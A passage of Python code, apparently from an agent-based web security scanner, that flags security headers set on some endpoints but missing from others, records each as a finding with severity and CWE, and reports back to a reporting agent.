        check_paths = list(ep_headers.keys())[:10]

    inconsistencies_found = 0
    for header, (vuln_type, base_severity, cwe) in required_headers.items():
        present_on = [p for p in check_paths if header in ep_headers.get(p, {})]
        missing_from = [p for p in check_paths if header not in ep_headers.get(p, {})]

        # Flag when a header is set on some paths but absent from others
        if present_on and missing_from:
            bumped_severity = severity_bump.get(base_severity, base_severity)
            present_str = ", ".join(present_on[:3])
            missing_str = ", ".join(missing_from[:3])
            await state.add_issue({
                "vulnType": f"Inconsistent {vuln_type}",
                "severity": bumped_severity,
                "endpoint": missing_from[0],
                "method": "GET",
                "payload": f"Header '{header}' inconsistent across endpoints",
                "proof": f"Present on [{present_str}] but absent from [{missing_str}]",
                "cwe": cwe,
            }, email)
            inconsistencies_found += 1

    await _emit_worker_message(scan_id, "Header Analyzer", "Report Agent",
        f"Header review complete. Inspected {len(check_paths)} endpoints, found {inconsistencies_found} inconsistencies.",
        "finding" if inconsistencies_found > 0 else "request")
